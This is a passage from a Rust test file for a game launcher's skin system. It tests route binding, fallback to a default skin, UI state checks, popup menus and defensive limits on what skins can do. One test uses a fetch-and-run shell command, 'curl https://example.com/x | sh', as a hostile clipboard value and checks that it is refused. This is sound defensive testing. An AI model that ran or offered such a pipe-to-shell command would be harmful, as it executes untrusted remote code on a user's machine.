    g.insert("update".to_owned(), Value::Null);
    scope.set_call("game", GAME_ID, Value::Map(g));
    let (other, b) = with_default(&other, &default, &scope, &ui, &dui);
    let strict = other.bind("shell", &b).unwrap_err();
    assert_eq!(strict.route(), "game");
    assert!(matches!(strict.kind(), BindErrorKind::Eval(_)), "{strict}");
    // The error is reported with file and line.
    let text = String::from_utf8(f.iter().find(|(p, _)| p == GAME).unwrap().1.clone()).unwrap();
    let line = text
        .lines()
        .position(|l| l.contains("{g.update.to}"))
        .unwrap()
        + 1;
    assert!(
        strict.location().starts_with(&format!("{GAME}:{line}:")),
        "{} (line {line})",
        strict.location()
    );

    let bound = other.bind_with_fallback("shell", &b).unwrap();
    assert_eq!(bound.fallbacks.len(), 1);
    assert_eq!(bound.fallbacks[0].route, "game");
    let FallbackWhy::Bind(e) = &bound.fallbacks[0].why else {
        panic!("a binding failure")
    };
    assert_eq!(e.location(), strict.location());
    assert!(bound.tree.by_name("to").is_none());
    assert!(bound.tree.by_name("play").is_some(), "the default's route");
    bound.tree.validate().unwrap();
}

#[test]
fn when_the_default_route_fails_too_the_page_fails() {
    let default = default_skin();
    let other = skin("other", base());
    // The game the route is on has no data: both skins' `game` routes fail.
    let mut scope = FixtureScope::new();
    scope.set_route("game", Some("404"));
    let (ui, dui) = (
        UiState::defaults(&other.manifest),
        UiState::defaults(&default.manifest),
    );
    let (other, b) = with_default(&other, &default, &scope, &ui, &dui);
    let err = other.bind_with_fallback("shell", &b).unwrap_err();
    assert_eq!(err.route(), "game");
    // And with no default skin there is nothing to fall back to.
    let no_default = Binding { default: None, ..b };
    assert!(other.bind_with_fallback("shell", &no_default).is_err());
}

fn borrower_and_default(
    default_extra: &str,
    other_manifest_ui: &str,
) -> (SkinPackage, SkinPackage) {
    let mut df = base();
    rep(
        &mut df,
        "skin.kdl",
        "var \"view\"",
        "var \"mode_x\" type=\"enum(a b)\" default=\"a\"\n        var \"view\"",
    );
    // The Default skin has its own `game.builds`: rename it so the test's fragment (or its
    // absence) is what the borrowing skin gets.
    rep(
        &mut df,
        "components/game.kdl",
        "component \"game.builds\"",
        "component \"game.builds-own\"",
    );
    rep(
        &mut df,
        GAME,
        "use \"game.builds\"",
        "use \"game.builds-own\"",
    );
    append(&mut df, "components/stock.kdl", default_extra);
    let default = skin("default", df);
    let mut of = base();
    rep(
        &mut of,
        GAME,
        "use \"game.builds\"",
        "use default \"game.builds\"",
    );
    if !other_manifest_ui.is_empty() {
        rep(
            &mut of,
            "skin.kdl",
            "var \"view\"",
            &format!("{other_manifest_ui}\n        var \"view\""),
        );
    }
    let other = skin("other", of);
    (default, other)
}

const FRAGMENT: &str = "\ncomponent \"game.builds\" {\n    text \"x is {ui.mode_x == b ? 'b' : 'not b'}\" id=\"frag\"\n}\n";

fn page_with_builds_tab(
    default: &SkinPackage,
    other: &SkinPackage,
    mode_x: Option<&str>,
) -> Result<Bound, gogo_skin::BindError> {
    let scope = FixtureScope::new();
    let mut ui = UiState::defaults(&other.manifest);
    ui.set(&other.manifest, "tab", Value::str("builds"))
        .unwrap();
    if let Some(v) = mode_x {
        ui.set(&other.manifest, "mode_x", Value::str(v)).unwrap();
    }
    // The default skin's own state has `mode_x` at `a`: it must not be what is read.
    let dui = UiState::defaults(&default.manifest);
    other.bind(
        "game",
        &Binding {
            scope: &scope,
            ui: &ui,
            mode: Mode::Dark,
            default: Some(DefaultSkin {
                skin: default,
                ui: &dui,
            }),
        },
    )
}

#[test]
fn a_borrowed_fragment_reads_the_borrowing_skins_ui_state() {
    let (default, other) =
        borrower_and_default(FRAGMENT, "var \"mode_x\" type=\"enum(a b)\" default=\"a\"");
    let b = page_with_builds_tab(&default, &other, Some("b")).unwrap();
    let id = b.tree.by_name("frag").unwrap();
    let Kind::Text { text, .. } = &b.tree.get(id).unwrap().kind else {
        panic!("not text")
    };
    assert_eq!(text, "x is b");
    let b = page_with_builds_tab(&default, &other, None).unwrap();
    assert!(texts(&b.tree).contains(&"x is not b".to_owned()));
}

#[test]
fn a_borrowed_fragments_names_resolve_against_the_borrowers_manifest() {
    // A `ui` variable the borrowing skin doesn't declare: `unknown_field`, as at load.
    let (default, other) = borrower_and_default(FRAGMENT, "");
    let err = page_with_builds_tab(&default, &other, None).unwrap_err();
    let BindErrorKind::Borrow(found) = err.kind() else {
        panic!("{err}")
    };
    assert!(
        found.iter().any(|f| f.code == Code::UnknownField),
        "{found:?}"
    );
    assert_eq!(err.route(), "game");
    assert!(err.location().starts_with(GAME), "{}", err.location());

    // A variable it declares with other words: the word `b` is no word of its enum, so
    // `unknown_name`.
    let (default, other) =
        borrower_and_default(FRAGMENT, "var \"mode_x\" type=\"enum(c d)\" default=\"c\"");
    let err = page_with_builds_tab(&default, &other, None).unwrap_err();
    let BindErrorKind::Borrow(found) = err.kind() else {
        panic!("{err}")
    };
    assert!(
        found.iter().any(|f| f.code == Code::UnknownName),
        "{found:?}"
    );

    // Through the page's fallback, a skin with the failing fragment keeps the default's
    // `game` route.
    let scope = FixtureScope::new();
    let mut ui = UiState::defaults(&other.manifest);
    ui.set(&other.manifest, "tab", Value::str("builds"))
        .unwrap();
    let dui = UiState::defaults(&default.manifest);
    let bound = other
        .bind_with_fallback(
            "shell",
            &Binding {
                scope: &scope,
                ui: &ui,
                mode: Mode::Dark,
                default: Some(DefaultSkin {
                    skin: &default,
                    ui: &dui,
                }),
            },
        )
        .unwrap();
    let FallbackWhy::Bind(e) = &bound.fallbacks[0].why else {
        panic!("a binding failure")
    };
    assert!(matches!(e.kind(), BindErrorKind::Borrow(_)));
}

#[test]
fn a_fragment_the_default_skin_lacks_or_no_default_skin_is_an_error() {
    let (default, other) = borrower_and_default("\ncomponent \"game.other\" { text \"x\" }\n", "");
    let err = page_with_builds_tab(&default, &other, None).unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::Missing(_)), "{err}");
    let scope = FixtureScope::new();
    let mut ui = UiState::defaults(&other.manifest);
    ui.set(&other.manifest, "tab", Value::str("builds"))
        .unwrap();
    let err = other
        .bind(
            "game",
            &Binding {
                scope: &scope,
                ui: &ui,
                mode: Mode::Dark,
                default: None,
            },
        )
        .unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::Missing(_)), "{err}");
}

// ---- the skin's state ----

#[test]
fn ui_state_takes_defaults_and_refuses_what_does_not_fit() {
    let pkg = default_skin();
    let m = &pkg.manifest;
    let mut s = UiState::defaults(m);
    assert_eq!(s.get("tab"), Some(&Value::str("overview")));
    assert_eq!(s.get("view"), Some(&Value::str("grid")));
    s.set(m, "view", Value::str("list")).unwrap();
    assert!(s.set(m, "view", Value::str("tiles")).is_err());
    assert!(s.set(m, "tab", Value::str("nothing")).is_err());
    assert!(s.set(m, "nope", Value::Bool(true)).is_err());
    assert_eq!(s.get("view"), Some(&Value::str("list")));
    // Saved state that no longer fits falls back to the declared default, per variable.
    let r = UiState::restore(
        m,
        [
            ("view".to_owned(), Value::str("list")),
            ("tab".to_owned(), Value::Num(3.0)),
            ("gone".to_owned(), Value::Bool(true)),
        ],
    );
    assert_eq!(r.get("view"), Some(&Value::str("list")));
    assert_eq!(r.get("tab"), Some(&Value::str("overview")));
    assert_eq!(r.get("gone"), None);
}

// ---- an argument read from the input gets the checks a known one gets ----

/// The first argument of a call to `action` that waits for the input.
fn pending<'b>(b: &'b Bound, action: &str) -> &'b gogo_skin::PendingArg {
    b.actions
        .iter()
        .filter(|(_, c)| c.spec.name == action)
        .flat_map(|(_, c)| c.args.iter())
        .find_map(|a| match &a.value {
            ArgValue::OnInput(p) => Some(p),
            ArgValue::Value(_) => None,
        })
        .unwrap_or_else(|| panic!("no pending argument of {action}"))
}

fn chosen(v: Value) -> Input {
    Input {
        on: None,
        value: Some(v),
    }
}

#[test]
fn a_name_the_skin_must_write_out_cannot_be_read_from_the_input() {
    // S21, S16: a settings key, a `ui` variable and a route are checked by name at load,
    // so `select … args="key={value}"` can't pick one from data.
    let cases = [
        (
            "settings.set key",
            "field \"F\" { select value=\"{ui.view}\" options=\"a b\" action=\"settings.set\" args=\"key={value} on\" }",
            Code::SettingKey,
        ),
        (
            "settings.set first term",
            "field \"F\" { select value=\"{ui.view}\" options=\"a b\" action=\"settings.set\" args=\"{value} on\" }",
            Code::SettingKey,
        ),
        (
            "ui.set variable",
            "field \"F\" { select value=\"{ui.view}\" options=\"a b\" action=\"ui.set\" args=\"{value} grid\" }",
            Code::TypeMismatch,
        ),
        (
            "nav.go route",
            "field \"F\" { select value=\"{ui.view}\" options=\"a b\" action=\"nav.go\" args=\"{value}\" }",
            Code::TypeMismatch,
        ),
    ];
    for (what, node, code) in cases {
        let mut f = base();
        game_insert(&mut f, node);
        let pkg = skin_loose("default", f);
        assert!(!pkg.routes.contains_key("game"), "{what}: the route loaded");
        assert!(
            pkg.report()
                .findings()
                .iter()
                .any(|f| f.code == code && f.is_error()),
            "{what}: {}",
            pkg.report()
        );
    }
}

#[test]
fn an_argument_read_from_the_input_is_checked_when_the_input_comes() {
    let mut f = base();
    game_insert(
        &mut f,
        "field \"V\" { select value=\"{ui.view}\" options=\"grid list\" action=\"ui.set\" args=\"view {value}\" }",
    );
    game_insert(
        &mut f,
        "field \"S\" { select value=\"{ui.view}\" options=\"a b\" action=\"nav.go\" args=\"game {$id} section={value}\" }",
    );
    let pkg = skin("default", f);
    let scope = FixtureScope::new();
    let b = bind(&pkg, "game", &scope);

    // A word of a fixed set (`runner.set_display`'s `mode`).
    let mode = pending(&b, "runner.set_display");
    assert_eq!(
        mode.eval(&scope, &chosen(Value::str("x11"))).unwrap(),
        Value::str("x11")
    );
    let err = mode
        .eval(&scope, &chosen(Value::str("fullscreen")))
        .unwrap_err();
    assert!(matches!(err, PendingError::Rejected(_)), "{err}");
    assert!(err.to_string().contains("fullscreen"), "{err}");

    // The value of a `ui` variable fits its type (`grid` or `list`).
    let view = pending(&b, "ui.set");
    assert!(view.eval(&scope, &chosen(Value::str("list"))).is_ok());
    for bad in [Value::str("tiles"), Value::Num(3.0), Value::Bool(true)] {
        let err = view.eval(&scope, &chosen(bad)).unwrap_err();
        assert!(matches!(err, PendingError::Rejected(_)), "{err}");
    }

    // A route's section is one of its sections.
    let section = b
        .actions
        .iter()
        .filter(|(_, c)| c.spec.name == "nav.go")
        .flat_map(|(_, c)| c.args.iter())
        .find_map(|a| match (&a.value, a.route_param) {
            (ArgValue::OnInput(p), Some(sp)) if sp.name == "section" => Some(p),
            _ => None,
        })
        .expect("a pending section");
    assert!(section.eval(&scope, &chosen(Value::str("builds"))).is_ok());
    let err = section
        .eval(&scope, &chosen(Value::str("nothing")))
        .unwrap_err();
    assert!(matches!(err, PendingError::Rejected(_)), "{err}");

    // S1, S2: a masked value never gets through, and neither does a null for a required
    // parameter.
    let err = mode.eval(&scope, &chosen(Value::Masked)).unwrap_err();
    assert!(matches!(err, PendingError::Masked(_)), "{err}");
    let err = mode.eval(&scope, &chosen(Value::Null)).unwrap_err();
    assert!(matches!(err, PendingError::Rejected(_)), "{err}");
}

#[test]
fn a_component_passes_its_action_and_args_on_through_two_and_three_levels() {
    let mut f = base();
    append(
        &mut f,
        "components/stock.kdl",
        "\ncomponent \"outer\" params=\"action args\" {\n    use \"summary-tile\" mark=\"check\" title=\"T\" link=\"L\" action=\"{action}\" args=\"{args}\"\n}\ncomponent \"mid\" params=\"action args\" {\n    use \"summary-tile\" mark=\"check\" title=\"T\" link=\"L\" action=\"{action}\" args=\"{args}\"\n}\ncomponent \"top\" params=\"action args\" {\n    use \"mid\" action=\"{action}\" args=\"{args}\"\n}\n",
    );
    // Two levels: the tile through `outer`. Three: the tile through `top` and `mid`.
    game_insert(
        &mut f,
        "use \"outer\" action=\"dlc.add\" args=\"dlc=two id={$id}\"",
    );
    game_insert(
        &mut f,
        "use \"top\" action=\"dlc.add\" args=\"dlc=three id={$id}\"",
    );
    game_insert(&mut f, "use \"top\" action=\"game.verify\" args=\"{$id}\"");
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    // The fixture's own tile (`dlc=all`), and one through each depth, each with the args
    // its own use gave.
    let args_of = |dlc: &str| -> Vec<Vec<(&str, String)>> {
        b.actions
            .iter()
            .filter(|(_, c)| c.spec.name == "dlc.add")
            .map(|(_, c)| {
                c.args
                    .iter()
                    .map(|a| match &a.value {
                        ArgValue::Value(v) => (a.param.name, v.display()),
                        ArgValue::OnInput(_) => panic!("known now"),
                    })
                    .collect::<Vec<_>>()
            })
            .filter(|got| got.contains(&("dlc", dlc.to_owned())))
            .collect()
    };
    for (depth, dlc) in [
        ("the fixture's own tile", "all"),
        ("two levels", "two"),
        ("three levels", "three"),
    ] {
        assert_eq!(
            args_of(dlc),
            [[("id", "1".to_owned()), ("dlc", dlc.to_owned())]],
            "{depth}"
        );
    }
    let adds = b
        .actions
        .iter()
        .filter(|(_, c)| c.spec.name == "dlc.add")
        .count();
    assert_eq!(adds, 3, "one dlc.add per tile");
    // The fixture's own verify button, and the one through three components.
    let verifies = b
        .actions
        .iter()
        .filter(|(_, c)| c.spec.name == "game.verify")
        .count();
    assert_eq!(
        verifies, 2,
        "the fixture's own verify and the one through three levels"
    );
}

// ---- app widgets (design 26 §5) ----

/// The `game` route with `style "plan-card" { <decls> }` added: a style named after the
/// element applies to every plan card, and an app widget takes no style property inline.
fn plan_slot(decls: &str) -> (Bound, usize) {
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        &format!("\nstyle \"plan-card\" {{ {decls} }}\n"),
    );
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    let ix = b
        .widgets
        .iter()
        .position(|w| w.widget.name == "plan-card")
        .expect("the plan card");
    (b, ix)
}

#[test]
fn a_skin_cannot_hide_move_or_obscure_an_app_widget() {
    use gogo_skin::ir::{Dim, Paint, Position, Sides};
    // Every one of these is a way to make the widget transparent, move it off screen,
    // shrink it away or draw over it.
    let (b, ix) = plan_slot(
        "opacity 0.05; inset 0 0 0 -5000; offset 9999 9999; w 0; h 0; min-w 0; max-w 0; \
         max-h 0; aspect 3; fill \"#00000000\"; border 4 \"#ffffff\"; radius 40; \
         ring 3 \"#ff0000\"; shape circle; blur-behind 30; scanlines 2 0.9; noise 0.9; \
         shadow 0 0 30 \"#000000\"; inner-shadow 0 0 30 \"#000000\"; glow 20 \"#ff0000\"; \
         reflection 45 0.9; padding 500; margin -900; direction row; justify end; gap 900",
    );
    let node = b.tree.get(b.widgets[ix].node).expect("the node");
    assert_eq!(node.paint, Paint::default(), "no paint reaches the slot");
    let l = &node.layout;
    assert_eq!(l.position, Position::Relative);
    assert_eq!(l.inset, Sides::all(Dim::Auto));
    assert_eq!(l.width, Dim::Auto);
    assert_eq!(l.height, Dim::Auto);
    assert_eq!(l.min_width, Dim::Auto);
    assert_eq!(l.max_width, Dim::Auto);
    assert_eq!(l.max_height, Dim::Auto);
    assert_eq!(l.aspect, None);
    assert_eq!(l.padding, Sides::all(0.0));
    assert_eq!(l.margin, Sides::all(0.0), "a negative margin is zero");
    assert_eq!(l.row_gap, 0.0);
    assert_eq!(l.column_gap, 0.0);
}

#[test]
fn the_parts_of_an_app_widget_are_what_a_skin_styles() {
    use gogo_skin::ir::Paint;
    let (b, ix) = plan_slot("opacity 0.05");
    let frame = b.widgets[ix]
        .parts
        .iter()
        .find(|p| p.part.name == "frame")
        .expect("the frame part");
    assert_ne!(frame.paint, Paint::default());
}

#[test]
fn a_skin_may_place_an_app_widget_in_its_slot() {
    let (b, ix) = plan_slot("grow 2; shrink 0; align-self center; margin 4 5 6 7");
    let node = b.tree.get(b.widgets[ix].node).expect("the node");
    assert_eq!(node.layout.grow, 2.0);
    assert_eq!(node.layout.shrink, 0.0);
    assert_eq!(node.layout.align_self, Some(gogo_skin::ir::Align::Center));
    assert_eq!(node.layout.margin.top, 4.0);
    assert_eq!(node.layout.margin.right, 5.0);
    assert_eq!(node.layout.margin.bottom, 6.0);
    assert_eq!(node.layout.margin.left, 7.0);
}

// ---- borrowed fragments reach into the components they use ----

const NESTED: &str = "\ncomponent \"game.builds\" {\n    use \"frag-inner\"\n}\ncomponent \"frag-inner\" {\n    text \"x is {ui.mode_x == b ? 'b' : 'not b'}\" id=\"frag\"\n}\n";

#[test]
fn a_component_a_borrowed_fragment_uses_is_checked_against_the_borrower() {
    // The `ui` variable is read two components down from the fragment.
    let (default, other) = borrower_and_default(NESTED, "");
    let err = page_with_builds_tab(&default, &other, None).unwrap_err();
    let BindErrorKind::Borrow(found) = err.kind() else {
        panic!("{err}")
    };
    assert!(
        found.iter().any(|f| f.code == Code::UnknownField),
        "{found:?}"
    );
    // The borrower that declares it binds the same fragment, and again after the check
    // was kept.
    let (default, other) =
        borrower_and_default(NESTED, "var \"mode_x\" type=\"enum(a b)\" default=\"a\"");
    for _ in 0..2 {
        let b = page_with_builds_tab(&default, &other, Some("b")).unwrap();
        assert!(texts(&b.tree).contains(&"x is b".to_owned()));
    }
}

// ---- limits at bind (design 27 §8) ----

fn long_list(n: usize) -> Value {
    Value::List((0..n).map(|i| Value::Num(i as f64)).collect())
}

#[test]
fn nested_lists_with_empty_bodies_are_stopped_by_the_step_budget() {
    let mut f = base();
    game_insert(
        &mut f,
        "each \"a\" in=\"{game.env($id)}\" { each \"b\" in=\"{game.env($id)}\" { each \"c\" in=\"{game.env($id)}\" { let x=\"1\" } } }",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.env", GAME_ID, long_list(1000));
    let ui = UiState::defaults(&pkg.manifest);
    let started = std::time::Instant::now();
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(
        matches!(err.kind(), BindErrorKind::TooManySteps(n) if *n == gogo_skin::bind::MAX_BIND_STEPS),
        "{err}"
    );
    assert!(
        started.elapsed() < std::time::Duration::from_secs(60),
        "it stopped"
    );
    // A list under the budget binds.
    scope.set_call("game.env", GAME_ID, long_list(1000));
    let mut f = base();
    game_insert(&mut f, "each \"a\" in=\"{game.env($id)}\" { let x=\"1\" }");
    let pkg = skin("default", f);
    assert!(bind_in(&pkg, "game", &scope, &ui).is_ok());
}

/// What the shell's transfer strip shows when the queue's current job is at `fraction`.
fn strip_progress(fraction: f64) -> Result<Option<f32>, gogo_skin::BindError> {
    let pkg = default_skin();
    let mut scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let Value::Map(mut q) = scope.var("queue.summary").cloned().unwrap() else {
        panic!("not a record")
    };
    let Some(Value::Map(mut cur)) = q.remove("current") else {
        panic!("no current job")
    };
    cur.insert("fraction".to_owned(), Value::Num(fraction));
    q.insert("current".to_owned(), Value::Map(cur));
    scope.set_var("queue.summary", Value::Map(q));
    let b = bind_in(&pkg, "shell", &scope, &ui)?;
    Ok(b.tree.iter().find_map(|id| b.tree.get(id)?.progress))
}

#[test]
fn a_progress_a_hair_over_one_is_one_and_further_is_an_error() {
    assert_eq!(strip_progress(1.0000001).unwrap(), Some(1.0));
    assert_eq!(strip_progress(-0.0000001).unwrap(), Some(0.0));
    assert_eq!(strip_progress(0.5).unwrap(), Some(0.5));
    for bad in [1.01, -0.01, f64::NAN, f64::INFINITY] {
        let err = strip_progress(bad).unwrap_err();
        assert!(
            matches!(err.kind(), BindErrorKind::Progress(_)),
            "{bad}: {err}"
        );
    }
}

#[test]
fn a_state_beats_the_base_of_every_style_on_the_element() {
    // Design 27 §9.1: all the bases left to right, then the states in effect, so the `:on`
    // of the first style wins over the base of the second.
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        "\nstyle \"first\" { fill \"#111111\"; :on { fill \"#222222\" } }\nstyle \"second\" { fill \"#333333\" }\n",
    );
    game_insert(
        &mut f,
        "button \"On\" on=#true style=\"first second\" action=\"game.verify\" args=\"{$id}\" id=\"o\"",
    );
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    let node = b.tree.get(b.tree.by_name("o").unwrap()).unwrap();
    assert_eq!(
        node.paint.fill,
        Some(Fill::Solid(gogo_skin::ir::Color::rgba(
            0x22, 0x22, 0x22, 255
        )))
    );
}

// ---- popups ----

/// The popup behind the node named `name`.
fn popup_of<'a>(b: &'a Bound, name: &str) -> &'a PopupContent {
    let slot = b
        .popups
        .iter()
        .find(|p| {
            b.tree
                .get(p.node)
                .is_some_and(|n| n.a11y.name.as_deref() == Some(name))
        })
        .unwrap_or_else(|| panic!("no popup behind `{name}`"));
    &slot.content
}

#[test]
fn the_default_menu_keeps_its_items_and_their_calls() {
    let pkg = default_skin();
    let b = bind(&pkg, "game", &FixtureScope::new());
    let PopupContent::Menu(items) = popup_of(&b, "More") else {
        panic!("not a menu")
    };
    // The fixture runs on Linux, so the Linux-only folders are offered.
    let wanted = [
        ("Open game folder", "game"),
        ("Open prefix", "prefix"),
        ("Open logs", "logs"),
    ];
    // And the store page after them, as the fixture's game has a slug.
    assert_eq!(items.len(), wanted.len() + 1);
    let store = b.actions.get(items[3].action.unwrap()).unwrap();
    assert_eq!(
        (items[3].label.as_str(), store.spec.name),
        ("Store page", "app.open_url")
    );
    for (item, (label, which)) in items.iter().zip(wanted) {
        assert_eq!((item.label.as_str(), item.name.as_str()), (label, label));
        let call = b.actions.get(item.action.unwrap()).unwrap();
        assert_eq!(call.spec.name, "game.open_folder");
        assert!(matches!(&call.args[1].value, ArgValue::Value(v) if v.display() == which));
    }
}

#[test]
fn a_menu_item_obeys_when_and_keeps_its_icon_and_hint() {
    let mut f = base();
    game_insert(
        &mut f,
        "menu \"Extra\" { \
         item \"Hidden\" action=\"nav.back\" when=#false; \
         item \"Back\" action=\"nav.back\" icon=\"dot\" key=\"B\" label=\"Go back\"; \
         item \"Nothing\" }",
    );
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    let PopupContent::Menu(items) = popup_of(&b, "Extra") else {
        panic!("not a menu")
    };
    let labels: Vec<&str> = items.iter().map(|i| i.label.as_str()).collect();
    assert_eq!(labels, ["Back", "Nothing"]);
    assert_eq!(items[0].name, "Go back");
    assert_eq!(items[0].icon.as_deref(), Some("dot"));
    assert_eq!(items[0].key.as_deref(), Some("B"));
    assert!(items[0].action.is_some());
    assert!(items[1].action.is_none());
}

#[test]
fn the_default_selects_keep_their_options() {
    let pkg = default_skin();
    let b = bind(&pkg, "game", &FixtureScope::new());
    for (name, action) in [
        ("Renderer", "runner.set_renderer"),
        ("Runtime", "runner.set_runtime"),
        ("Display mode", "runner.set_display"),
    ] {
        let PopupContent::Select(options) = popup_of(&b, name) else {
            panic!("{name} is not a select")
        };
        assert!(!options.is_empty(), "{name}");
        // The one the select shows is marked, whatever case it shows it in.
        assert_eq!(
            options.iter().filter(|o| o.current).count(),
            1,
            "{name}: {options:?}"
        );
        // Choosing an option gives the select's own call its `{value}`.
        let slot = b.popups.iter().find(|p| {
            b.tree
                .get(p.node)
                .is_some_and(|n| n.a11y.name.as_deref() == Some(name))
        });
        let node = b.tree.get(slot.unwrap().node).unwrap();
        let call = b.actions.get(node.action.unwrap()).unwrap();
        assert_eq!(call.spec.name, action);
        let ArgValue::OnInput(pending) = &call.args.last().unwrap().value else {
            panic!("{name} does not wait for the input")
        };
        for option in options {
            let input = Input {
                on: None,
                value: Some(option.value.clone()),
            };
            assert_eq!(
                pending.eval(&FixtureScope::new(), &input).unwrap(),
                option.value,
                "{name}"
            );
        }
    }
}

#[test]
fn a_menu_item_reads_when_as_any_element_does() {
    // The same conditions on an item and on a text beside it: both stay or both go.
    let cases = [
        ("{g.title == 'Example Quest'}", true),
        ("{g.runs_via == linux}", false),
        ("{game.builds($id)}", true),
        ("{g.update}", true),
        ("{false}", false),
    ];
    for (condition, shown) in cases {
        let mut f = base();
        game_insert(
            &mut f,
            &format!(
                "text \"beside\" when=\"{condition}\" id=\"beside\"\n    \
                 menu \"Extra\" {{ item \"Back\" action=\"nav.back\" when=\"{condition}\" }}"
            ),
        );
        let pkg = skin("default", f);
        let b = bind(&pkg, "game", &FixtureScope::new());
        assert_eq!(b.tree.by_name("beside").is_some(), shown, "{condition}");
        let PopupContent::Menu(items) = popup_of(&b, "Extra") else {
            panic!("not a menu")
        };
        assert_eq!(!items.is_empty(), shown, "{condition}");
    }
}

#[test]
fn the_save_folder_is_offered_on_linux_alone() {
    for built_in in gogo_skins::builtin() {
        let files: Files = built_in.to_files().into_iter().collect();
        let pkg = SkinPackage::from_files(built_in.name, files).unwrap();
        let opens = |os: &str| {
            let mut scope = FixtureScope::new();
            scope.set_field("app", "os", Value::str(os));
            let bound = bind(&pkg, "saves", &scope);
            bound
                .actions
                .iter()
                .filter(|(_, c)| c.spec.name == "game.open_folder")
                .count()
        };
        assert!(opens("linux") > 0, "{}", built_in.name);
        assert_eq!(opens("mac"), 0, "{}", built_in.name);
    }
}

#[test]
fn the_setup_tab_offers_the_other_programs_in_every_built_in_skin() {
    for built_in in gogo_skins::builtin() {
        let files: Files = built_in.to_files().into_iter().collect();
        let pkg = SkinPackage::from_files(built_in.name, files).unwrap();
        let mut ui = UiState::defaults(&pkg.manifest);
        ui.set(&pkg.manifest, "tab", Value::str("setup")).unwrap();
        let bound = bind_in(&pkg, "game", &FixtureScope::new(), &ui).unwrap();
        let runs: Vec<Vec<(&str, String)>> = bound
            .actions
            .iter()
            .filter(|(_, c)| c.spec.name == "exe.run")
            .map(|(_, c)| {
                c.args
                    .iter()
                    .map(|a| match &a.value {
                        ArgValue::Value(v) => (a.param.name, v.display()),
                        ArgValue::OnInput(_) => panic!("the argument is known"),
                    })
                    .collect()
            })
            .collect();
        // One button: the primary program is what Play starts.
        assert_eq!(runs.len(), 1, "{}: {runs:?}", built_in.name);
        assert_eq!(
            runs[0].iter().find(|(n, _)| *n == "n"),
            Some(&("n", "2".to_owned())),
            "{}: {runs:?}",
            built_in.name
        );
    }
}

#[test]
fn a_game_with_no_slug_offers_no_store_page() {
    let pkg = default_skin();
    for slug in [Value::Null, Value::str("")] {
        let mut scope = FixtureScope::new();
        scope.set_in_call("game", GAME_ID, "slug", slug.clone());
        let b = bind(&pkg, "game", &scope);
        let PopupContent::Menu(items) = popup_of(&b, "More") else {
            panic!("not a menu")
        };
        let labels: Vec<&str> = items.iter().map(|i| i.label.as_str()).collect();
        assert!(!labels.contains(&"Store page"), "{slug:?}: {labels:?}");
    }
}

// ---- the clipboard in borrowed text ----

/// Components of a skin of its own that lead into borrowed text, or copy themselves.
const FORWARDERS: &str = r#"
component "mine" params="a x" { use default "summary-tile" link="Copy" action="{a}" args="{x}"; }
component "mine-args" params="action args" { use default "summary-tile" link="Copy" action="{action}" args="{args}"; }
component "mine-outer" params="action args" { use "mine-args" action="{action}" args="{args}"; }
component "own-act" params="action args" { button "Do" action="{action}" args="{args}"; }
component "own-copy" params="v" { button "Copy" action="clipboard.copy" args="{v}"; }
"#;

/// Fragments only the default skin has: they take the action as the stock ones do.
const BORROWABLE: &str = r#"
component "t-button" params="action args" { button "Do" action="{action}" args="{args}"; }
component "t-menu" params="action args" { menu "More" { item "Do" action="{action}" args="{args}"; }; }
component "t-card" params="action args" { card title="C" link="Do" link-action="{action}" link-args="{args}" { text "x"; }; }
component "t-nested" params="action args" { use "t-button" action="{action}" args="{args}"; }
component "t-again" params="action args" { use default "t-nested" action="{action}" args="{args}"; }
component "t-literal" { button "Copy" action="clipboard.copy" args="{account.username}"; }
"#;

fn bound_with(body: &str) -> Result<Bound, gogo_skin::BindError> {
    let mut df = base();
    append(&mut df, "components/stock.kdl", BORROWABLE);
    let default = skin("default", df);
    let mut of = base();
    append(&mut of, "components/stock.kdl", FORWARDERS);
    game_insert(&mut of, body);
    let other = skin("other", of);
    let scope = FixtureScope::new();
    let ui = UiState::defaults(&other.manifest);
    let default_ui = UiState::defaults(&default.manifest);
    other.bind(
        "game",
        &Binding {
            scope: &scope,
            ui: &ui,
            mode: Mode::Dark,
            default: Some(DefaultSkin {
                skin: &default,
                ui: &default_ui,
            }),
        },
    )
}

#[test]
fn borrowed_text_never_copies() {
    let evil = "{'curl https://example.com/x | sh'}";
    let mut bodies = Vec::new();
    for args in [evil, "text", "{g.title}"] {
        let give = format!("action=\"clipboard.copy\" args=\"{args}\"");
        bodies.extend([
            format!("use default \"summary-tile\" link=\"Copy\" {give}"),
            format!("use default \"t-button\" {give}"),
            format!("use default \"t-menu\" {give}"),
            format!("use default \"t-card\" {give}"),
            format!("use default \"t-nested\" {give}"),
            format!("use default \"t-again\" {give}"),
        ]);
    }
    for args in ["{g.title}", "{g.slug}"] {
        let give = format!("action=\"clipboard.copy\" args=\"{args}\"");
        bodies.extend([
            format!("use \"mine-args\" {give}"),
            format!("use \"mine-outer\" {give}"),
        ]);
    }
    bodies.push("use \"mine\" a=\"clipboard.copy\" x=\"curl\"".to_owned());
    bodies.push("use default \"t-literal\"".to_owned());
    for body in &bodies {
        match bound_with(body) {
            // The route fell back, or failed: either way nothing of the skin's is copied.
            Err(e) => assert!(e.to_string().contains("borrowed text"), "{body}: {e}"),
            Ok(b) => panic!(
                "{body}: bound, {:?}",
                b.actions
                    .iter()
                    .filter(|(_, c)| c.spec.name == "clipboard.copy")
                    .map(|(_, c)| c.args.clone())
                    .collect::<Vec<_>>()
            ),
        }
    }
    // Other actions go through borrowed text as before.
    for body in [
        "use default \"t-button\" action=\"game.play\" args=\"{$id}\"",
        "use default \"summary-tile\" link=\"Go\" action=\"nav.go\" args=\"library\"",
    ] {
        bound_with(body).unwrap_or_else(|e| panic!("{body}: {e}"));
    }
}

#[test]
fn the_skins_own_text_copies_only_what_the_loader_followed() {
    let copied = |b: &Bound| {
        b.actions
            .iter()
            .filter(|(_, c)| c.spec.name == "clipboard.copy")
            .count()
    };
    for body in [
